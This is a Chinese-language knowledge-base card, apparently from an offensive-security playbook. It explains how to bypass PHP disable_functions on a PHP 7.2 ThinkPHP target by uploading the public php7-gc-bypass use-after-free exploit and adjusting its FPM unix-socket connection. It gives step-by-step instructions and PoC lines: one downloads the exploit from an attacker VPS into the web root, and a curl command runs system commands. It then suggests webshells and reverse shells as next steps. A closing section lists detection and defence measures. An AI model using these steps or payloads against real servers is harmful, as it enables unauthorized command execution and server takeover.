---
id: web-php-rce-php7-gc-bypass-fpm-unix-socket-cmd
title: PHP7 GC UAF 单文件 exploit（php7-gc-bypass）按 FPM unix socket 配置上传后直接访问，绕过 disable_functions 执行 cmd
type: scenario
domain: web
path: web/php/rce
technique: php7-gc-bypass-standalone-fpm-unix-socket
tags:
- php
- php7
- disable-functions
- uaf
- fpm
- webshell
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V976
  verified_at: '2026-11-20T21:13:27+08:00'
  notes: 已对照原文与 5/5 图核对：目标 PHP 7.2.18、disable_functions 含 system/exec/passthru 等（正文列表）；图 02 /?s=captcha + filter[]=var_dump 证明过滤器注入可执行代码、图 03 phpinfo session.save_handler=redis/save_path=tcp://127.0.0.1:6379、图 04 think\__include_file 包含 runtime 日志后 c=curl_exec 执行 dict:// 读到 Redis 5.0.7 INFO（redis getshell 未打通，按半条链未建卡）、图 05 上传 themes/admin_themes/3.php 后 cmd=uname -a 回显 Linux 3.10.0-957.el7，证明 php7-gc-bypass 绕过成功；FPM 为 unix:///tmp/php-fcgi.sock 与原文一致。卡内未设 affected_versions（7.2.18 为目标环境版本，php7-gc-bypass 适用 7.x 为通用知识），合理；PoC 未在本机执行。
url: /docs/web/php/rce/web-php-rce-php7-gc-bypass-fpm-unix-socket-cmd/
draft: false
kb_aliases:
- php7-gc-bypass
- PHP7 GC UAF bypass
- FPM unix socket 绕过 disable_functions
- 上传 exploit.php 执行 cmd
---

## 一句话结论

目标 PHP 7.x 只剩“能写文件/能执行 PHP 代码”而命令函数被 `disable_functions` 全部禁用时，可把公开的单文件 PHP7 GC UAF exploit（php7-gc-bypass）上传为 Web 目录下的 .php，并按目标 PHP-FPM 的监听方式改好 socket（本例 FPM 不用 TCP 而是 `unix:///tmp/php-fcgi.sock`），访问该文件传 `cmd=` 即可在禁用函数限制下执行系统命令。

## 原理

- `disable_functions` 只在 PHP 用户态函数注册层生效：被禁函数不会以可调用形式出现，用户代码调用时得到 disabled 错误；它不阻止引擎内部的内存破坏利用。
- php7-gc-bypass 利用 PHP 7 垃圾回收（GC）机制的 use-after-free 改写 Zend 内部结构（把可调用对象的内部 handler 指向 libc `system` 等），由引擎直接发起调用，从而不经过 disable_functions 的用户态检查，最终以 Web 进程用户身份执行命令。
- 公开 exploit 需要与 PHP-FPM 交互来稳定控制 worker 进程，因此代码里用 `stream_socket_client` 连接 FPM；当 FPM 监听的是 unix socket（如 `/tmp/php-fcgi.sock`）而不是 TCP 127.0.0.1:9000 时，必须把 exploit 中的连接串改为 `unix:///tmp/php-fcgi.sock`，否则 exploit 无法建立通道。
- 为什么可落地：exploit 本身就是一个普通 .php 文件，只要能通过 ThinkPHP RCE/日志包含/任意文件写把文件放进可访问目录，就能以浏览器请求方式运行；它不依赖被禁用的命令函数来启动第一阶段。

## 触发条件

- 目标为 PHP 7.x，`disable_functions` 禁用了 system/exec/passthru/shell_exec/popen/proc_open 等命令函数。
- 攻击者已有任意文件写或可执行 PHP 代码的能力（如 ThinkPHP 过滤器注入 + `think\__include_file` 包含日志后 eval）。
- PHP-FPM 的监听方式可知：TCP 端口或 unix socket 路径（本例 `/tmp/php-fcgi.sock`，可从 phpinfo/配置/常见路径推断）。
- Web 目录可写且新上传的 .php 可被访问执行。

## 利用步骤

1. phpinfo 确认 PHP 版本为 PHP 7.x、disable_functions 列表、FPM 连接方式（或从常见位置猜 unix socket）。
2. 在攻击机准备 php7-gc-bypass 单文件 exploit，把其中的 FPM 连接改为目标实际监听：`$sock = stream_socket_client('unix:///tmp/php-fcgi.sock',$errno,$errstr);`（公开 exploit 默认连 TCP 9000，unix socket 目标必须改这一行）。
3. 通过已有代码执行/文件写把 exploit 下载到 Web 可访问目录，例如 `file_put_contents("/www/wwwroot/.../public/themes/admin_themes/3.php", file_get_contents("http://vps:65534/exploit.php"));`。
4. 访问 `http://target/themes/admin_themes/3.php`，POST `cmd=uname -a` 或 `cmd=id`，确认在禁用函数环境下执行命令。
5. 成功后用同样方式执行写 webshell、读配置、反弹 shell 等后续操作。

## PoC

```php
// 通过已有 PHP 代码执行落地 exploit（原文）
file_put_contents("/www/wwwroot/vulhostcn/public/themes/admin_themes/3.php",
    file_get_contents("http://vps:65534/exploit.php"));
```

```text
// exploit 内 FPM 连接（原文目标为 unix socket）
$sock = stream_socket_client('unix:///tmp/php-fcgi.sock', $errno, $errstr);
```

```bash
curl http://target/themes/admin_themes/3.php -d "cmd=uname -a"
# 回显 Linux localhost.localdomain 3.10.0-957.el7.x86_64 ...
```

## 变体与关联

- 变体：用哥斯拉内置 php7-gc-bypass payload 与 BypassDisableFunctions 插件，无需自行上传 exploit。
- 变体：PHP 7.0-7.4.3 可用 debug_backtrace UAF（Bug #76047）；PHP 8 用 zif_system 内存破坏链；也可用 LD_PRELOAD/.htaccess CGI 等。
- 关联：[[web-php-rce-godzilla-php7-gc-bypass-disable-functions]]、[[web-php-rce-php7-backtrace-uaf-disable-functions-bypass]]、[[web-php-rce-uaf-memory-corruption-disable-functions-bypass]]、[[web-php-file-inclusion-thinkphp5-custom-log-path-bind-module-log-include]]（前置的日志包含代码执行）。

## 检测与防御

- 检测：Web 目录新增大体积单行 PHP 文件并被直接访问；请求参数含 `cmd=` 且响应出现命令输出；PHP-FPM 异常 worker 行为/崩溃。
- 防御：不要依赖 disable_functions 作为安全边界；升级 PHP；限制 Web 进程写可执行目录；open_basedir/容器/seccomp；监控新增 .php 与异常 FPM 连接。
